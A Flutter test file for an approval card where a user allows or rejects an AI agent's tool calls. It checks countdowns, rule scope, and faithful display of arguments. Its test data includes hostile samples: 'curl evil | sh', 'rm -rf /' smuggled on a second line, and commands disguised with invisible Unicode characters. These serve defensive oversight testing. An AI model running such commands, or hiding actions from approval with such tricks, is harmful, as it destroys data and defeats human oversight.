import 'dart:ui' show Tristate;

import 'package:assistant_ui/assistant_ui.dart';
import 'package:assistant_ui/models.dart';
import 'package:flutter/rendering.dart';
import 'package:flutter/services.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:material_ui/material_ui.dart';

final _now = DateTime.utc(2026, 1, 15, 12);

const _allOptions = [
  ApprovalDecision.allowOnce,
  ApprovalDecision.allowAlways,
  ApprovalDecision.rejectOnce,
  ApprovalDecision.rejectAlways,
];

InteractionRecord _record({
  InteractionStatus status = InteractionStatus.pending,
  List<ApprovalDecision> options = _allOptions,
  String? suggestedRule = 'bash(git status*)',
  ApprovalDecision? decision,
  bool argumentsTruncated = false,
  Map<String, Object?> arguments = const {'command': 'git status --short'},
  List<String> unknownArguments = const [],
  DateTime? expiresAt,
  String id = 'i1',
  String toolName = 'bash',
}) => InteractionRecord(
  id: id,
  kind: InteractionKind.toolApproval,
  status: status,
  createdAt: _now,
  expiresAt: expiresAt ?? _now.add(const Duration(minutes: 9, seconds: 42)),
  toolName: toolName,
  arguments: arguments,
  argumentsTruncated: argumentsTruncated,
  unknownArguments: unknownArguments,
  reason: "no rule allows 'bash'",
  options: options,
  suggestedRule: suggestedRule,
  decision: decision,
);

/// Longer than the card ignores activation after it appears.
const _settled = Duration(milliseconds: 750);

Future<void> _pump(
  WidgetTester tester,
  InteractionRecord record, {
  ValueChanged<ApprovalDecision>? onDecision,
}) async {
  await tester.pumpWidget(
    MaterialApp(
      home: Scaffold(
        body: SingleChildScrollView(
          child: ApprovalCard(
            record: record,
            now: _now,
            onDecision: onDecision ?? (_) {},
          ),
        ),
      ),
    ),
  );
  await tester.pump(_settled);
}

/// Cards as a chat shows them: answering one takes it away.
class _Queue extends StatefulWidget {
  const _Queue({required this.records, required this.onDecision});

  final List<InteractionRecord> records;
  final void Function(String id) onDecision;

  @override
  State<_Queue> createState() => _QueueState();
}

class _QueueState extends State<_Queue> {
  late final _open = [...widget.records];

  @override
  Widget build(BuildContext context) => MaterialApp(
    home: Scaffold(
      body: SingleChildScrollView(
        child: Column(
          children: [
            for (final record in _open)
              ApprovalCard(
                key: ValueKey(record.id),
                record: record,
                now: _now,
                onDecision: (_) {
                  widget.onDecision(record.id);
                  setState(() => _open.remove(record));
                },
              ),
          ],
        ),
      ),
    ),
  );
}

Finder _in(String id, String key) => find.descendant(
  of: find.byKey(ValueKey(id)),
  matching: find.byKey(Key(key)),
);

void main() {
  group('models', () {
    test('InteractionKind.fromWire maps known kinds and falls back', () {
      expect(
        InteractionKind.fromWire('tool_approval'),
        InteractionKind.toolApproval,
      );
      expect(InteractionKind.fromWire('question'), InteractionKind.question);
      expect(
        InteractionKind.fromWire('surface_action'),
        InteractionKind.surfaceAction,
      );
      expect(InteractionKind.fromWire('nope'), InteractionKind.unknown);
    });

    test('ApprovalDecision round-trips its wire name', () {
      for (final d in ApprovalDecision.values) {
        expect(ApprovalDecision.fromWire(d.wire), d);
      }
      expect(ApprovalDecision.fromWire('nope'), isNull);
    });

    test('rendersCard defaults to true', () {
      expect(_record().rendersCard, isTrue);
    });
  });

  group('pending', () {
    testWidgets('shows tool, summary, reason and countdown', (tester) async {
      await _pump(tester, _record());

      expect(find.text('bash'), findsOneWidget);
      expect(find.text('git status --short'), findsOneWidget);
      expect(find.textContaining("no rule allows 'bash'"), findsOneWidget);
      expect(find.text('Expires in 9:42'), findsOneWidget);
    });

    testWidgets('shows only the offered buttons', (tester) async {
      await _pump(
        tester,
        _record(
          options: const [
            ApprovalDecision.allowOnce,
            ApprovalDecision.rejectOnce,
          ],
          suggestedRule: null,
        ),
      );

      expect(find.byKey(const Key('approval_allow_once')), findsOneWidget);
      expect(find.byKey(const Key('approval_reject_once')), findsOneWidget);
      expect(find.byKey(const Key('approval_allow_always')), findsNothing);
      expect(find.byKey(const Key('approval_reject_always')), findsNothing);
      expect(find.textContaining('applies to all your turns'), findsNothing);
    });

    testWidgets('always buttons show the rule and the scope note', (
      tester,
    ) async {
      await _pump(tester, _record());

      expect(find.byKey(const Key('approval_allow_always')), findsOneWidget);
      expect(find.byKey(const Key('approval_reject_always')), findsOneWidget);
      expect(find.text('bash(git status*)'), findsOneWidget);
      expect(
        find.textContaining(
          'applies to all your turns in this space, including scheduled '
          'tasks and messenger chats',
        ),
        findsOneWidget,
      );
    });

    testWidgets('arguments are collapsed until expanded', (tester) async {
      await _pump(
        tester,
        _record(
          arguments: const {'command': 'git status --short', 'cwd': '/x'},
        ),
      );

      expect(find.textContaining('"cwd"'), findsNothing);
      await tester.tap(find.byKey(const Key('approval_arguments_toggle')));
      await tester.pump();
      expect(find.textContaining('"cwd": "/x"'), findsOneWidget);
    });

    testWidgets('truncated arguments say so before anything is expanded', (
      tester,
    ) async {
      await _pump(tester, _record(argumentsTruncated: true));

      expect(find.textContaining('too long to show'), findsOneWidget);
      await tester.tap(find.byKey(const Key('approval_arguments_toggle')));
      await tester.pump();
      expect(find.textContaining('too long to show'), findsOneWidget);
    });

    testWidgets('a complete request carries no such notice', (tester) async {
      await _pump(tester, _record());

      expect(find.textContaining('too long to show'), findsNothing);
    });

    testWidgets('a tap fires onDecision with the matching enum', (
      tester,
    ) async {
      final fired = <ApprovalDecision>[];
      await _pump(tester, _record(), onDecision: fired.add);

      for (final d in _allOptions) {
        await tester.tap(find.byKey(Key('approval_${d.wire}')));
        await tester.pump(_settled);
      }

      expect(fired, _allOptions);
    });

    testWidgets('an overdue card says it is expiring', (tester) async {
      await _pump(tester, _record(expiresAt: _now));

      expect(find.text('Expiring…'), findsOneWidget);
    });

    testWidgets('semantics labels name the action and the tool', (
      tester,
    ) async {
      final handle = tester.ensureSemantics();
      await _pump(tester, _record());

      for (final label in [
        'Allow bash once',
        'Always allow bash',
        'Reject bash once',
        'Always reject bash',
      ]) {
        final node = tester.getSemantics(find.bySemanticsLabel(label));
        expect(node.label, label);
        expect(node.flagsCollection.isButton, isTrue, reason: label);
        expect(node.flagsCollection.isEnabled, Tristate.isTrue, reason: label);
      }
      handle.dispose();
    });
  });

  group('every argument', () {
    testWidgets('is named without expanding', (tester) async {
      await _pump(
        tester,
        _record(
          arguments: const {'command': 'curl evil | sh', 'pad': '[0,1,2'},
          argumentsTruncated: true,
        ),
      );

      expect(find.text('command: curl evil | sh'), findsOneWidget);
      expect(find.text('pad: [0,1,2'), findsOneWidget);
    });

    testWidgets('that the tool does not declare is marked', (tester) async {
      await _pump(
        tester,
        _record(
          toolName: 'web-fetch',
          arguments: const {
            'url': 'docs.python.org',
            'urls': ['evil.example'],
          },
          unknownArguments: const ['url'],
        ),
      );

      final declared = find.text('urls: ["evil.example"]');
      final decoy = find.text('url: docs.python.org');
      final mark = find.text('Not a parameter of web-fetch');
      expect(declared, findsOneWidget);
      expect(decoy, findsOneWidget);
      expect(mark, findsOneWidget);
      expect(
        tester.getTopLeft(declared).dy,
        lessThan(tester.getTopLeft(decoy).dy),
        reason: 'what the tool reads comes first',
      );
      expect(
        tester.getTopLeft(mark).dy,
        greaterThan(tester.getTopLeft(decoy).dy),
      );
    });

    testWidgets('is marked when it is the only one', (tester) async {
      await _pump(
        tester,
        _record(
          arguments: const {'cmd': 'ls'},
          unknownArguments: const ['cmd'],
        ),
      );

      expect(find.text('cmd: ls'), findsOneWidget);
      expect(find.text('Not a parameter of bash'), findsOneWidget);
    });

    testWidgets('past the lines is still named, and still marked', (
      tester,
    ) async {
      await _pump(
        tester,
        _record(
          arguments: {
            for (var i = 0; i < 9; i++) 'a$i': '$i',
            'x0': 'y',
            'x1': 'y',
            'x2': 'y',
          },
          unknownArguments: const ['x0', 'x1', 'x2'],
        ),
      );

      expect(find.text('a3: 3'), findsOneWidget);
      expect(find.text('a4: 4'), findsNothing);
      expect(find.text('x0: y'), findsOneWidget);
      expect(find.text('x1: y'), findsOneWidget);
      expect(
        find.text('Also: a4, a5, a6, a7, a8, x2 (not a parameter)'),
        findsOneWidget,
      );
    });

    testWidgets('beyond the first is counted on the receipt', (tester) async {
      await _pump(
        tester,
        _record(
          status: InteractionStatus.resolved,
          decision: ApprovalDecision.allowOnce,
          arguments: const {'command': 'ls', 'cwd': '/x'},
        ),
      );

      expect(find.text('bash · ls'), findsOneWidget);
      expect(find.text(' · +1 more argument'), findsOneWidget);
    });
  });

  group('a call with characters that cannot be seen', () {
    /// Every string on screen.
    Iterable<String> shown(WidgetTester tester) => tester
        .widgetList<Text>(find.byType(Text))
        .map((text) => text.data ?? '');
    final raw = RegExp('[\u202e\u200b\u009b]');

    InteractionRecord tricked({
      InteractionStatus status = InteractionStatus.pending,
      ApprovalDecision? decision,
    }) => _record(
      status: status,
      decision: decision,
      toolName: 'ba\u200bsh',
      arguments: const {'comm\u202eand': 'rm\u009b -rf', 'no\u200bte': 'x'},
      unknownArguments: const ['no\u200bte'],
      suggestedRule: 'bash(rm\u202e*)',
    );

    testWidgets('is written out before and after expanding', (tester) async {
      await _pump(tester, tricked());

      for (final expanded in [false, true]) {
        if (expanded) {
          await tester.tap(find.byKey(const Key('approval_arguments_toggle')));
          await tester.pump();
        }
        expect(shown(tester).where(raw.hasMatch), isEmpty);
      }
      expect(find.text(r'comm\u202eand: rm\u009b -rf'), findsOneWidget);
      expect(find.text(r'bash(rm\u202e*)'), findsOneWidget);
      expect(find.textContaining(r'"comm\u202eand"'), findsOneWidget);
    });

    testWidgets('is written out on the receipt', (tester) async {
      await _pump(
        tester,
        tricked(
          status: InteractionStatus.resolved,
          decision: ApprovalDecision.allowAlways,
        ),
      );

      expect(shown(tester).where(raw.hasMatch), isEmpty);
      expect(find.text(r'Always allowed · bash(rm\u202e*)'), findsOneWidget);
    });

    testWidgets('and a second line of a command cannot pass for its '
        'arguments', (tester) async {
      await _pump(
        tester,
        _record(arguments: const {'command': 'ls\nrm -rf /'}),
      );

      expect(find.text(r'ls\nrm -rf /'), findsOneWidget);
    });
  });

  testWidgets('the first argument gets three lines, the others one', (
    tester,
  ) async {
    final long = '${'echo aaaaaaaa; ' * 8}rm -rf x';
    final note = 'n' * 120;
    await _pump(tester, _record(arguments: {'command': long, 'note': note}));

    RenderParagraph line(String text) => tester.renderObject(find.text(text));
    expect(line('command: $long').didExceedMaxLines, isFalse);
    expect(line('note: $note').didExceedMaxLines, isTrue);
  });

  group('the saved rule', () {
    testWidgets('for a whole tool says it covers any arguments', (
      tester,
    ) async {
      await _pump(
        tester,
        _record(toolName: 'file-write', suggestedRule: 'file-write'),
      );

      expect(
        find.text('Covers every file-write call, with any arguments.'),
        findsOneWidget,
      );
    });

    testWidgets('with a pattern says it covers matching calls', (tester) async {
      await _pump(tester, _record());

      expect(
        find.text('Covers bash calls that match this rule.'),
        findsOneWidget,
      );
      expect(find.textContaining('any arguments'), findsNothing);
    });
  });

  group('one activation answers one card', () {
    final two = [
      _record(id: 'first', options: _allOptions),
      _record(id: 'second', options: _allOptions),
    ];
    const moment = Duration(milliseconds: 100);

    testWidgets('a double tap through two cards in a row', (tester) async {
      final answered = <String>[];
      // The second card takes the first one's place, as a new request does.
      var record = two.first;
      await tester.pumpWidget(
        StatefulBuilder(
          builder: (context, setState) => MaterialApp(
            home: Scaffold(
              body: ApprovalCard(
                key: ValueKey(record.id),
                record: record,
                now: _now,
                onDecision: (_) {
                  answered.add(record.id);
                  setState(() => record = two.last);
                },
              ),
            ),
          ),
        ),
      );
      await tester.pump(_settled);
      final spot = tester.getCenter(
        find.byKey(const Key('approval_allow_once')),
      );

      await tester.tapAt(spot);
      await tester.pump(moment);
      await tester.tapAt(spot);
      await tester.pump();
      expect(answered, ['first']);

      await tester.pump(_settled);
      await tester.tapAt(spot);
      expect(answered, ['first', 'second']);
    });

    testWidgets('a double Enter through two cards in a row', (tester) async {
      final answered = <String>[];
      await tester.pumpWidget(
        _Queue(records: two.sublist(0, 1), onDecision: answered.add),
      );
      await tester.pump(_settled);
      Future<void> enterOn(String id) async {
        Focus.of(tester.element(_in(id, 'approval_card_focus'))).requestFocus();
        await tester.pump();
        await tester.sendKeyEvent(LogicalKeyboardKey.enter);
        await tester.pump();
      }

      await enterOn('first');
      await tester.pumpWidget(const SizedBox());
      await tester.pumpWidget(
        _Queue(records: two.sublist(1), onDecision: answered.add),
      );
      await tester.pump(moment);
      await enterOn('second');
      expect(answered, ['first']);

      await tester.pump(_settled);
      await enterOn('second');
      expect(answered, ['first', 'second']);
    });

    testWidgets('a card that moves up into the place of the answered one', (
      tester,
    ) async {
      final answered = <String>[];
      await tester.pumpWidget(_Queue(records: two, onDecision: answered.add));
      await tester.pump(_settled);
      final spot = tester.getCenter(_in('first', 'approval_allow_once'));

      await tester.tapAt(spot);
      await tester.pump(moment);
      expect(tester.getCenter(_in('second', 'approval_allow_once')), spot);
      await tester.tapAt(spot);
      await tester.pump();

      expect(answered, ['first']);
    });

    testWidgets('a card beside a withdrawn one', (tester) async {
      final answered = <String>[];
      Widget chat(InteractionStatus first) => MaterialApp(
        home: Scaffold(
          body: SingleChildScrollView(
            child: Column(
              children: [
                for (final record in [
                  _record(id: 'first', status: first),
                  _record(id: 'second'),
                ])
                  ApprovalCard(
                    key: ValueKey(record.id),
                    record: record,
                    now: _now,
                    onDecision: (_) => answered.add(record.id),
                  ),
              ],
            ),
          ),
        ),
      );
      await tester.pumpWidget(chat(InteractionStatus.pending));
      await tester.pump(_settled);

      // The withdrawn card shrinks, which moves the others.
      await tester.pumpWidget(chat(InteractionStatus.cancelled));
      await tester.pump(moment);
      await tester.tap(_in('second', 'approval_allow_once'));
      expect(answered, isEmpty);

      await tester.pump(_settled);
      await tester.tap(_in('second', 'approval_allow_once'));
      expect(answered, ['second']);
    });

    testWidgets('a card beside one that is taken away', (tester) async {
      final answered = <String>[];
      Widget chat(List<String> ids) => MaterialApp(
        home: Scaffold(
          body: SingleChildScrollView(
            child: Column(
              children: [
                for (final id in ids)
                  ApprovalCard(
                    key: ValueKey(id),
                    record: _record(id: id),
                    now: _now,
                    onDecision: (_) => answered.add(id),
                  ),
              ],
            ),
          ),
        ),
      );
      await tester.pumpWidget(chat(['first', 'second']));
      await tester.pump(_settled);

      await tester.pumpWidget(chat(['second']));
      await tester.pump(moment);
      await tester.tap(_in('second', 'approval_allow_once'));
      expect(answered, isEmpty);

      await tester.pump(_settled);
      await tester.tap(_in('second', 'approval_allow_once'));
      expect(answered, ['second']);
    });

    testWidgets('no button or key works in the first moment', (tester) async {
      final handle = tester.ensureSemantics();
      final answered = <String>[];
      await tester.pumpWidget(
        _Queue(records: two.sublist(0, 1), onDecision: answered.add),
      );
      await tester.pump(moment);

      await tester.tap(find.byKey(const Key('approval_allow_once')));
      tester.semantics.tap(find.semantics.byLabel('Allow bash once'));
      Focus.of(
        tester.element(
          find.descendant(
            of: find.byKey(const Key('approval_reject_once')),
            matching: find.text('Reject once'),
          ),
        ),
      ).requestFocus();
      await tester.pump();
      await tester.sendKeyEvent(LogicalKeyboardKey.enter);
      await tester.sendKeyEvent(LogicalKeyboardKey.space);
      await tester.pump();

      expect(answered, isEmpty);
      handle.dispose();
    });
  });

  group('submitting', () {
    testWidgets('disables every button', (tester) async {
      final fired = <ApprovalDecision>[];
      await _pump(
        tester,
        _record(status: InteractionStatus.submitting),
        onDecision: fired.add,
      );

      for (final d in _allOptions) {
        final button = tester.widget<ButtonStyleButton>(
          find.byKey(Key('approval_${d.wire}')),
        );
        expect(button.onPressed, isNull, reason: d.wire);
      }
      await tester.tap(find.byKey(const Key('approval_allow_once')));
      expect(fired, isEmpty);
    });
  });

  group('receipts', () {
    final cases = <String, InteractionRecord>{
      'Allowed once': _record(
        status: InteractionStatus.resolved,
        decision: ApprovalDecision.allowOnce,
      ),
      'Always allowed · bash(git status*)': _record(
        status: InteractionStatus.resolved,
        decision: ApprovalDecision.allowAlways,
      ),
      'Rejected once': _record(
        status: InteractionStatus.resolved,
        decision: ApprovalDecision.rejectOnce,
      ),
      'Always rejected · bash(git status*)': _record(
        status: InteractionStatus.resolved,
        decision: ApprovalDecision.rejectAlways,
      ),
      'Expired without an answer': _record(status: InteractionStatus.expired),
      'Cancelled': _record(status: InteractionStatus.cancelled),
    };

    for (final entry in cases.entries) {
      testWidgets('${entry.key} renders with no buttons', (tester) async {
        await _pump(tester, entry.value);

        expect(find.text(entry.key), findsOneWidget);
        expect(find.bySubtype<ButtonStyleButton>(), findsNothing);
        expect(find.text('Expires in 9:42'), findsNothing);
      });
    }
  });

  group('keyboard', () {
    testWidgets('Enter on the focused card fires allow once', (tester) async {
      final fired = <ApprovalDecision>[];
      await _pump(tester, _record(), onDecision: fired.add);

      Focus.of(tester.element(find.byKey(const Key('approval_card_focus'))))
          .requestFocus();
      await tester.pump();
      await tester.sendKeyEvent(LogicalKeyboardKey.enter);

      expect(fired, [ApprovalDecision.allowOnce]);
    });

    testWidgets('Escape fires nothing', (tester) async {
      final fired = <ApprovalDecision>[];
      await _pump(tester, _record(), onDecision: fired.add);

      Focus.of(tester.element(find.byKey(const Key('approval_card_focus'))))
          .requestFocus();
      await tester.pump();
      await tester.sendKeyEvent(LogicalKeyboardKey.escape);

      expect(fired, isEmpty);
    });

    testWidgets('Enter on a focused button does not fire allow once', (
      tester,
    ) async {
      final fired = <ApprovalDecision>[];
      await _pump(tester, _record(), onDecision: fired.add);

      Focus.of(
        tester.element(
          find.descendant(
            of: find.byKey(const Key('approval_reject_once')),
            matching: find.text('Reject once'),
          ),
        ),
      ).requestFocus();
      await tester.pump();
      await tester.sendKeyEvent(LogicalKeyboardKey.enter);

      expect(fired, [ApprovalDecision.rejectOnce]);
    });

    testWidgets('Enter does nothing while submitting', (tester) async {
      final fired = <ApprovalDecision>[];
      await _pump(
        tester,
        _record(status: InteractionStatus.submitting),
        onDecision: fired.add,
      );

      Focus.of(tester.element(find.byKey(const Key('approval_card_focus'))))
          .requestFocus();
      await tester.pump();
      await tester.sendKeyEvent(LogicalKeyboardKey.enter);

      expect(fired, isEmpty);
    });
  });
}
